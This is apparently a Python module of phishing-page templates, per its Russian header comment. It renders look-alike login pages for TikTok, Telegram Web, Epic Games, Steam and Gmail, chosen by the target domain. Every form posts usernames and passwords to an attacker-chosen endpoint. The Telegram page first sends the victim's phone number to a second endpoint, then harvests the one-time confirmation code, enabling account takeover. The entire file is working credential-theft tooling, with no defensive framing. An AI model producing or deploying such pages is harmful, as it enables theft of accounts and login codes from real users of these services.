# templates.py
# Шаблоны фишинг-страниц. Без .format() — только __ACTION__ и __PHONE_ACTION__.

COMMON_CSS = """
*{box-sizing:border-box;margin:0;padding:0}
html,body{height:100%}
body{font-family:var(--font);background:var(--bg);color:var(--fg);min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;-webkit-font-smoothing:antialiased}
.card{width:100%;max-width:var(--w);background:var(--card);border-radius:var(--radius);padding:var(--pad);box-shadow:var(--shadow);border:var(--border_card)}
.logo{display:flex;justify-content:center;align-items:center;margin-bottom:24px}
.logo svg{height:var(--logo_h);width:auto;display:block}
h1{font-size:var(--h1);font-weight:700;text-align:center;margin-bottom:8px;color:var(--fg);letter-spacing:var(--ls)}
.sub{font-size:14px;text-align:center;color:var(--sub);margin-bottom:24px;line-height:1.4}
input[type=text],input[type=email],input[type=password],input[type=tel]{
  width:100%;padding:12px 14px;margin:8px 0;border:1px solid var(--border);border-radius:var(--input_r);
  font-size:15px;background:var(--input_bg);color:var(--fg);outline:none;transition:border-color .15s,box-shadow .15s;font-family:inherit;
}
input:focus{border-color:var(--accent);box-shadow:0 0 0 3px var(--accent_soft)}
.btn{width:100%;padding:12px;margin-top:14px;background:var(--accent);color:var(--btn_fg);border:none;border-radius:var(--input_r);font-size:15px;font-weight:700;cursor:pointer;transition:opacity .15s,transform .05s;font-family:inherit;letter-spacing:var(--btn_ls)}
.btn:hover{opacity:.92}
.btn:active{transform:scale(.99)}
.link{display:block;text-align:center;margin-top:16px;font-size:13px;color:var(--accent);text-decoration:none}
.link:hover{text-decoration:underline}
.foot{text-align:center;margin-top:24px;font-size:12px;color:var(--sub);line-height:1.6}
.foot a{color:var(--accent);text-decoration:none}
.check{display:flex;align-items:center;gap:8px;font-size:13px;color:var(--sub);margin-top:12px}
.check input{width:auto;margin:0}
"""

def wrap(title, theme, font, bg, fg, card, radius, pad, shadow, border_card, logo_h, h1, sub, border, input_bg, accent, accent_soft, btn_fg, input_r, width, ls, btn_ls, body):
    return f"""<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,viewport-fit=cover">
<meta name="theme-color" content="{theme}">
<title>{title}</title>
<style>:root{{
  --font:{font};--bg:{bg};--fg:{fg};--card:{card};--radius:{radius};--pad:{pad};
  --shadow:{shadow};--border_card:{border_card};--logo_h:{logo_h};--h1:{h1};--sub:{sub};
  --border:{border};--input_bg:{input_bg};--accent:{accent};--accent_soft:{accent_soft};
  --btn_fg:{btn_fg};--input_r:{input_r};--w:{width};--ls:{ls};--btn_ls:{btn_ls};
}}{COMMON_CSS}</style></head><body><div class="card">{body}</div></body></html>"""


# ── TikTok ────────────────────────────────────────────
TIKTOK_LOGO = """<svg viewBox="0 0 200 60" xmlns="http://www.w3.org/2000/svg">
<path d="M33.5 6h9.2c.6 5.4 3.6 9.8 8.4 12.2v9.2c-3.2-.2-6.2-1.2-8.8-2.8v15.2c0 9.6-7.8 17.4-17.4 17.4S7.5 49.4 7.5 39.8 15.3 22.4 24.9 22.4c.9 0 1.8.1 2.6.2v9.4c-.8-.2-1.7-.4-2.6-.4-4.6 0-8.3 3.7-8.3 8.3s3.7 8.3 8.3 8.3 8.3-3.7 8.3-8.3V6z" fill="#000"/>
<text x="70" y="42" font-family="Helvetica,Arial,sans-serif" font-size="30" font-weight="800" fill="#000" letter-spacing="-0.5">TikTok</text></svg>"""

TIKTOK_BODY = f"""
<div class="logo">{TIKTOK_LOGO}</div>
<h1>Log in to TikTok</h1>
<div class="sub">Manage your account, check notifications, comment on videos, and more.</div>
<form method="POST" action="__ACTION__" autocomplete="off">
<input name="login" type="text" placeholder="Phone number, email, or username" required autocomplete="username">
<input name="password" type="password" placeholder="Password" required autocomplete="current-password">
<div class="check"><input type="checkbox" id="r"><label for="r">Remember me</label></div>
<button class="btn" type="submit">Log in</button>
</form>
<a class="link" href="#">Forgot password?</a>
<div class="foot">Don't have an account? <a href="#">Sign up</a></div>
"""

TIKTOK = wrap(
    title="TikTok - Make Your Day", theme="#000000",
    font="-apple-system,BlinkMacSystemFont,Helvetica,Arial,sans-serif",
    bg="#ffffff", fg="#161823", card="#ffffff", radius="12px", pad="32px",
    shadow="0 2px 12px rgba(0,0,0,.08)", border_card="none",
    logo_h="44px", h1="22px", sub="#8a8b91", border="#e3e3e4", input_bg="#f8f8f8",
    accent="#fe2c55", accent_soft="rgba(254,44,85,.15)", btn_fg="#ffffff",
    input_r="6px", width="400px", ls="-0.2px", btn_ls="0", body=TIKTOK_BODY
)


# ── Telegram Web (светлая тема, флаги, без обрезки номера) ──
TG_LOGO = """<svg viewBox="0 0 160 160" xmlns="http://www.w3.org/2000/svg">
<circle cx="80" cy="80" r="80" fill="#229ED9"/>
<path d="M119.6 46.4c-1.4-.9-3.4-.6-5.9.4L35.8 77.2c-3.2 1.2-4.5 2.7-4.5 4.3 0 1.5 1.3 2.5 4.3 3.5l17.7 5.6 6.9 21.1c.8 2.3 1.9 3.1 3.6 3.1 1.6 0 2.8-.8 4.2-2.1l10.8-10.4 20.1 14.8c3.6 2 6.1 1 7.1-3.3l12.7-59.8c.9-4.2-.9-6.5-3.1-7.6zM65.3 92.4l43.3-27.3c1.9-1.2 3.6-.3 2.2.8L73.3 97.1l-1.7 15.6-6.3-20.3z" fill="#ffffff"/>
</svg>"""

COUNTRIES = [
    ("Нидерланды", "+31", "🇳🇱"),
    ("Россия", "+7", "🇷🇺"),
    ("Украина", "+380", "🇺🇦"),
    ("Казахстан", "+7", "🇰🇿"),
    ("Беларусь", "+375", "🇧🇾"),
    ("Узбекистан", "+998", "🇺🇿"),
    ("Кыргызстан", "+996", "🇰🇬"),
    ("Грузия", "+995", "🇬🇪"),
    ("Армения", "+374", "🇦🇲"),
    ("Азербайджан", "+994", "🇦🇿"),
    ("Молдова", "+373", "🇲🇩"),
    ("Таджикистан", "+992", "🇹🇯"),
    ("Туркменистан", "+993", "🇹🇲"),
    ("Турция", "+90", "🇹🇷"),
    ("Польша", "+48", "🇵🇱"),
    ("Германия", "+49", "🇩🇪"),
    ("Франция", "+33", "🇫🇷"),
    ("Италия", "+39", "🇮🇹"),
    ("Испания", "+34", "🇪🇸"),
    ("Великобритания", "+44", "🇬🇧"),
    ("США", "+1", "🇺🇸"),
    ("Канада", "+1", "🇨🇦"),
    ("Индия", "+91", "🇮🇳"),
    ("Китай", "+86", "🇨🇳"),
    ("Япония", "+81", "🇯🇵"),
    ("Южная Корея", "+82", "🇰🇷"),
    ("Бразилия", "+55", "🇧🇷"),
    ("Аргентина", "+54", "🇦🇷"),
    ("Мексика", "+52", "🇲🇽"),
    ("ОАЭ", "+971", "🇦🇪"),
    ("Израиль", "+972", "🇮🇱"),
    ("Другая", "+", "🌐"),
]

def _country_options():
    return "".join(f'<option value="{code}">{flag} {name} ({code})</option>' for name, code, flag in COUNTRIES)

TELEGRAM_BODY = f"""
<style>
:root{{
  --tg-blue:#229ED9;
  --tg-blue-dark:#1b87bd;
  --tg-text:#212121;
  --tg-sub:#707579;
  --tg-border:#dadce0;
}}
*{{box-sizing:border-box}}
html,body{{margin:0;padding:0;background:#ffffff;color:var(--tg-text);font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,Helvetica,Arial,sans-serif;-webkit-font-smoothing:antialiased;min-height:100%;overflow-x:hidden}}
.tg-body{{min-height:100vh;display:flex;align-items:center;justify-content:center;padding:16px;background:#ffffff}}
.tg-card{{width:100%;max-width:400px;background:#ffffff;border-radius:16px;padding:32px 28px 28px;box-shadow:0 2px 16px rgba(0,0,0,.08);animation:tgFade .35s ease}}
@keyframes tgFade{{from{{opacity:0;transform:translateY(10px)}}to{{opacity:1;transform:translateY(0)}}}}
.tg-logo{{display:flex;justify-content:center;margin-bottom:20px;animation:tgPop .45s cubic-bezier(.2,.8,.2,1)}}
@keyframes tgPop{{from{{opacity:0;transform:scale(.85)}}to{{opacity:1;transform:scale(1)}}}}
.tg-logo svg{{width:96px;height:96px;display:block}}
.tg-title{{font-size:22px;font-weight:700;text-align:center;margin-bottom:8px;color:var(--tg-text)}}
.tg-sub{{font-size:14px;color:var(--tg-sub);text-align:center;margin-bottom:24px;line-height:1.45}}
.tg-field{{position:relative;margin-bottom:14px}}
.tg-field label{{position:absolute;top:-7px;left:12px;background:#ffffff;padding:0 4px;font-size:11px;color:var(--tg-sub);z-index:2;transition:color .15s}}
.tg-field:focus-within label{{color:var(--tg-blue)}}
.tg-field select,.tg-field input{{width:100%;background:#ffffff;border:1px solid var(--tg-border);border-radius:10px;padding:14px;color:var(--tg-text);font-size:15px;outline:none;font-family:inherit;appearance:none;-webkit-appearance:none;transition:border-color .15s,box-shadow .15s}}
.tg-field select{{padding-right:36px;cursor:pointer}}
.tg-field input:focus,.tg-field select:focus{{border-color:var(--tg-blue);box-shadow:0 0 0 3px rgba(34,158,217,.15)}}
.tg-field .arrow{{position:absolute;right:14px;top:50%;transform:translateY(-50%);color:var(--tg-sub);pointer-events:none;font-size:16px;transition:transform .2s}}
.tg-field:focus-within .arrow{{transform:translateY(-50%) rotate(180deg)}}
.tg-phone-inner{{display:flex;align-items:center;width:100%;border:1px solid var(--tg-border);border-radius:10px;padding:0 12px;background:#ffffff;transition:border-color .15s,box-shadow .15s}}
.tg-phone-inner:focus-within{{border-color:var(--tg-blue);box-shadow:0 0 0 3px rgba(34,158,217,.15)}}
.tg-prefix{{color:var(--tg-text);font-size:15px;padding-right:8px;border-right:1px solid var(--tg-border);margin-right:8px;white-space:nowrap;flex:0 0 auto}}
.tg-phone-inner input{{border:none!important;box-shadow:none!important;margin:0!important;padding:14px 0!important;flex:1 1 auto;width:100%;min-width:0;background:transparent;font-variant-numeric:tabular-nums}}
.tg-error{{color:#e53935;font-size:12px;margin:-6px 0 10px 12px;display:none;animation:tgShake .3s ease}}
@keyframes tgShake{{0%,100%{{transform:translateX(0)}}25%{{transform:translateX(-3px)}}75%{{transform:translateX(3px)}}}}
.tg-next{{width:100%;background:var(--tg-blue);color:#ffffff;border:none;border-radius:10px;padding:14px;font-size:15px;font-weight:700;letter-spacing:.3px;cursor:pointer;margin-top:10px;transition:background .15s,transform .08s,opacity .15s}}
.tg-next:hover{{background:var(--tg-blue-dark)}}
.tg-next:active{{transform:scale(.985)}}
.tg-next:disabled{{opacity:.6;cursor:not-allowed}}
.tg-loading{{text-align:center;padding:22px 0;display:none}}
.spinner{{width:28px;height:28px;border:3px solid #e3e3e4;border-top-color:var(--tg-blue);border-radius:50%;animation:spin .8s linear infinite;margin:0 auto 12px}}
@keyframes spin{{to{{transform:rotate(360deg)}}}}
.tg-code-input{{letter-spacing:10px;text-align:center;font-size:22px!important;font-weight:700;padding:14px!important;font-variant-numeric:tabular-nums}}
.tg-step{{animation:tgStep .3s ease}}
@keyframes tgStep{{from{{opacity:0;transform:translateX(14px)}}to{{opacity:1;transform:translateX(0)}}}}
.tg-foot{{text-align:center;margin-top:20px;font-size:12px;color:#9aa0a6;opacity:.7}}
@media (max-width:380px){{
  .tg-card{{padding:26px 18px 22px;border-radius:14px}}
  .tg-logo svg{{width:80px;height:80px}}
  .tg-title{{font-size:20px}}
  .tg-sub{{font-size:13px}}
  .tg-field select,.tg-field input{{font-size:16px;padding:13px}}
  .tg-phone-inner input{{font-size:16px}}
}}
</style>

<div class="tg-body">
  <div class="tg-card">
    <div class="tg-logo">{TG_LOGO}</div>
    <div class="tg-title" id="tg-title">Вход в Telegram</div>
    <div class="tg-sub" id="tg-sub">Подтвердите страну и введите номер телефона, чтобы продолжить.</div>

    <form method="POST" action="__ACTION__" autocomplete="off" id="tg-form" novalidate>
      <div id="tg-step1" class="tg-step">
        <div class="tg-field">
          <label>Страна</label>
          <select id="tg-country" aria-label="Страна">{_country_options()}</select>
          <span class="arrow">⌄</span>
        </div>
        <div class="tg-field">
          <label>Номер телефона</label>
          <div class="tg-phone-inner">
            <span class="tg-prefix" id="tg-prefix">+31</span>
            <input name="login" type="tel" id="tg-phone" placeholder="6 1234 5678" required autocomplete="tel" inputmode="tel" aria-label="Номер телефона">
          </div>
        </div>
        <div class="tg-error" id="tg-error">Введите корректный номер телефона</div>
        <input name="password" type="hidden" id="tg-code-hidden" value="">
        <button class="tg-next" type="submit" id="tg-btn">Продолжить</button>
      </div>

      <div id="tg-step2" class="tg-step" style="display:none">
        <div class="tg-field">
          <label>Код подтверждения</label>
          <input name="password" type="text" id="tg-code" class="tg-code-input" placeholder="12345" maxlength="6" inputmode="numeric" autocomplete="one-time-code" aria-label="Код подтверждения">
        </div>
        <div class="tg-error" id="tg-error2">Введите код из 5–6 цифр</div>
        <button class="tg-next" type="submit" id="tg-btn2">Подтвердить</button>
      </div>
    </form>

    <div class="tg-loading" id="tg-loading">
      <div class="spinner"></div>
      <div class="tg-sub" style="margin:0">Отправляем код...</div>
    </div>

    <div class="tg-foot">Telegram Web</div>
  </div>
</div>

<script>
(function(){{
  var step=1,
      form=document.getElementById('tg-form'),
      s1=document.getElementById('tg-step1'),
      s2=document.getElementById('tg-step2'),
      loading=document.getElementById('tg-loading'),
      codeHidden=document.getElementById('tg-code-hidden'),
      title=document.getElementById('tg-title'),
      sub=document.getElementById('tg-sub'),
      country=document.getElementById('tg-country'),
      prefix=document.getElementById('tg-prefix'),
      phone=document.getElementById('tg-phone'),
      err=document.getElementById('tg-error'),
      err2=document.getElementById('tg-error2');

  function updatePrefix(){{
    prefix.textContent=country.value;
  }}

  function normalizeDigits(str){{
    return (str||'').replace(/[^0-9]/g,'');
  }}

  function formatPhone(d){{
    if(!d) return '';
    if(d.length<=3) return d;
    if(d.length<=6) return d.slice(0,3)+' '+d.slice(3);
    if(d.length<=9) return d.slice(0,3)+' '+d.slice(3,6)+' '+d.slice(6);
    return d.slice(0,3)+' '+d.slice(3,6)+' '+d.slice(6,9)+' '+d.slice(9);
  }}

  country.addEventListener('change', updatePrefix);
  updatePrefix();

  phone.addEventListener('input', function(){{
    var d=normalizeDigits(phone.value).slice(0,20);
    phone.value=formatPhone(d);
    err.style.display='none';
  }});

  form.addEventListener('submit', function(e){{
    if(step===1){{
      e.preventDefault();
      var digits=normalizeDigits(phone.value);
      if(digits.length<6){{
        err.style.display='block';
        phone.focus();
        return;
      }}
      err.style.display='none';
      var full=country.value+digits;

      s1.style.display='none';
      loading.style.display='block';
      sub.style.display='none';
      document.getElementById('tg-btn').disabled=true;

      var x=new XMLHttpRequest();
      x.open('POST','__PHONE_ACTION__',true);
      x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
      x.onload=function(){{
        setTimeout(function(){{
          loading.style.display='none';
          s2.style.display='block';
          title.textContent='Введите код';
          sub.style.display='block';
          sub.textContent='Мы отправили код подтверждения в Telegram.';
          step=2;
          document.getElementById('tg-code').focus();
          codeHidden.value=full;
          var hidden=document.createElement('input');
          hidden.type='hidden'; hidden.name='login'; hidden.value=full;
          form.appendChild(hidden);
        }}, 800);
      }};
      x.onerror=function(){{
        loading.style.display='none';
        s1.style.display='block';
        sub.style.display='block';
        document.getElementById('tg-btn').disabled=false;
      }};
      x.send('phone='+encodeURIComponent(full));
    }} else {{
      var code=normalizeDigits(document.getElementById('tg-code').value);
      if(code.length<4){{
        e.preventDefault();
        err2.style.display='block';
        return;
      }}
      err2.style.display='none';
      codeHidden.value=code;
      document.getElementById('tg-code').value=code;
      document.getElementById('tg-btn2').disabled=true;
    }}
  }});

  document.getElementById('tg-code').addEventListener('input', function(){{
    this.value=this.value.replace(/[^0-9]/g,'');
    err2.style.display='none';
  }});
}})();
</script>
"""

TELEGRAM = f"""<!DOCTYPE html>
<html lang="ru"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#ffffff">
<title>Telegram Web</title>
</head><body style="margin:0;padding:0;background:#ffffff">{TELEGRAM_BODY}</body></html>"""


# ── Epic Games ────────────────────────────────────────
EPIC_LOGO = """<svg viewBox="0 0 140 40" xmlns="http://www.w3.org/2000/svg">
<rect x="2" y="6" width="28" height="28" rx="3" fill="#fff"/>
<path d="M9 12h14v3h-10v3h8v3h-8v3h10v3H9z" fill="#000"/>
<text x="38" y="27" font-family="Helvetica,Arial,sans-serif" font-size="15" font-weight="800" fill="#fff" letter-spacing="0.5">EPIC GAMES</text></svg>"""

EPIC_BODY = f"""
<div class="logo">{EPIC_LOGO}</div>
<h1>Sign In</h1>
<div class="sub">Sign in to your Epic Games account</div>
<form method="POST" action="__ACTION__" autocomplete="off">
<input name="login" type="email" placeholder="Email Address" required autocomplete="email">
<input name="password" type="password" placeholder="Password" required autocomplete="current-password">
<button class="btn" type="submit">SIGN IN</button>
</form>
<a class="link" href="#">Forgot Your Password?</a>
<div class="foot">Don't have an Epic Games account? <a href="#">Sign Up</a></div>
"""

EPIC = wrap(
    title="Epic Games", theme="#000000",
    font="'Open Sans',Helvetica,Arial,sans-serif",
    bg="#121212", fg="#ffffff", card="#202020", radius="8px", pad="32px",
    shadow="0 4px 20px rgba(0,0,0,.6)", border_card="1px solid #2f2f2f",
    logo_h="36px", h1="22px", sub="#9a9a9a", border="#3a3a3a", input_bg="#2c2c2c",
    accent="#0074e4", accent_soft="rgba(0,116,228,.25)", btn_fg="#ffffff",
    input_r="4px", width="400px", ls="0", btn_ls="0.5px", body=EPIC_BODY
)


# ── Steam ─────────────────────────────────────────────
STEAM_LOGO = """<svg viewBox="0 0 200 60" xmlns="http://www.w3.org/2000/svg">
<circle cx="30" cy="30" r="26" fill="#1b2838"/>
<circle cx="30" cy="30" r="18" fill="#66c0f4"/>
<path d="M30 12a18 18 0 0112.7 5.3l-7.1 7.1a8 8 0 00-5.6-2.3v9.2a8 8 0 015.7 5.8l7-2.5a18 18 0 01-12.7 5.4 18 18 0 010-36z" fill="#1b2838"/>
<text x="68" y="40" font-family="Arial,sans-serif" font-size="28" font-weight="700" fill="#c7d5e0" letter-spacing="1">STEAM</text></svg>"""

STEAM_BODY = f"""
<div class="logo">{STEAM_LOGO}</div>
<h1>Sign in</h1>
<div class="sub">with your Steam account</div>
<form method="POST" action="__ACTION__" autocomplete="off">
<input name="login" type="text" placeholder="Steam account name or email" required autocomplete="username">
<input name="password" type="password" placeholder="Password" required autocomplete="current-password">
<div class="check"><input type="checkbox" id="r"><label for="r">Remember me</label></div>
<button class="btn" type="submit">Sign in</button>
</form>
<a class="link" href="#">Forgot your password?</a>
<div class="foot">Don't have a Steam account? <a href="#">Create one</a></div>
"""

STEAM = wrap(
    title="Sign In", theme="#1b2838",
    font="Arial,Helvetica,sans-serif",
    bg="#1b2838", fg="#c7d5e0", card="#2a475e", radius="4px", pad="32px",
    shadow="0 4px 24px rgba(0,0,0,.5)", border_card="none",
    logo_h="40px", h1="20px", sub="#8f98a0", border="#3d5a73", input_bg="#17232e",
    accent="#66c0f4", accent_soft="rgba(102,192,244,.25)", btn_fg="#1b2838",
    input_r="3px", width="400px", ls="0", btn_ls="0.3px", body=STEAM_BODY
)


# ── Gmail ─────────────────────────────────────────────
GMAIL_LOGO = """<svg viewBox="0 0 140 40" xmlns="http://www.w3.org/2000/svg">
<g transform="translate(4,6)">
<path d="M2 6v20h5V12l9 7 9-7v14h5V6l-11.5 9z" fill="#4285F4"/>
<path d="M2 6l11.5 9L2 24z" fill="#EA4335"/>
<path d="M25 6l-11.5 9L25 24z" fill="#FBBC05"/>
<path d="M2 24l11.5-9L25 24z" fill="#34A853"/>
</g>
<text x="44" y="28" font-family="Arial,sans-serif" font-size="22" font-weight="500" fill="#5f6368">Gmail</text></svg>"""

GMAIL_BODY = f"""
<div class="logo">{GMAIL_LOGO}</div>
<h1>Sign in</h1>
<div class="sub">to continue to Gmail</div>
<form method="POST" action="__ACTION__" autocomplete="off">
<input name="login" type="email" placeholder="Email or phone" required autocomplete="username">
<input name="password" type="password" placeholder="Enter your password" required autocomplete="current-password">
<button class="btn" type="submit">Next</button>
</form>
<a class="link" href="#">Forgot email?</a>
<div class="foot" style="margin-top:32px">Not your computer? Use Guest mode to sign in privately.<br><a href="#">Learn more</a></div>
"""

GMAIL = wrap(
    title="Gmail", theme="#1a73e8",
    font="'Google Sans',Roboto,Arial,sans-serif",
    bg="#f0f4f9", fg="#202124", card="#ffffff", radius="16px", pad="40px",
    shadow="0 2px 10px rgba(0,0,0,.1)", border_card="none",
    logo_h="40px", h1="24px", sub="#5f6368", border="#dadce0", input_bg="#ffffff",
    accent="#1a73e8", accent_soft="rgba(26,115,232,.15)", btn_fg="#ffffff",
    input_r="4px", width="420px", ls="0", btn_ls="0", body=GMAIL_BODY
)


# ── DEFAULT ───────────────────────────────────────────
DEFAULT_BODY = """
<h1>Sign in</h1>
<div class="sub">Enter your credentials to continue</div>
<form method="POST" action="__ACTION__" autocomplete="off">
<input name="login" type="text" placeholder="Login / email / phone" required>
<input name="password" type="password" placeholder="Password" required>
<button class="btn" type="submit">Sign in</button>
</form>
"""

DEFAULT = wrap(
    title="Sign in", theme="#333333",
    font="Arial,Helvetica,sans-serif",
    bg="#f0f0f0", fg="#222222", card="#ffffff", radius="8px", pad="40px",
    shadow="0 2px 12px rgba(0,0,0,.1)", border_card="none",
    logo_h="0px", h1="22px", sub="#666666", border="#cccccc", input_bg="#ffffff",
    accent="#0070ba", accent_soft="rgba(0,112,186,.15)", btn_fg="#ffffff",
    input_r="4px", width="380px", ls="0", btn_ls="0", body=DEFAULT_BODY
)


TEMPLATES = {
    "tiktok.com": TIKTOK,
    "t.me": TELEGRAM,
    "telegram.me": TELEGRAM,
    "telegram.org": TELEGRAM,
    "epicgames.com": EPIC,
    "steampowered.com": STEAM,
    "steamcommunity.com": STEAM,
    "gmail.com": GMAIL,
    "mail.google.com": GMAIL,
    "accounts.google.com": GMAIL,
}


def pick_template(target_url: str) -> str:
    low = target_url.lower()
    for key, tpl in TEMPLATES.items():
        if key in low:
            return tpl
    return DEFAULT


def render(target_url: str, action: str, phone_action: str = "") -> str:
    return (pick_template(target_url)
            .replace("__ACTION__", action)
            .replace("__PHONE_ACTION__", phone_action))
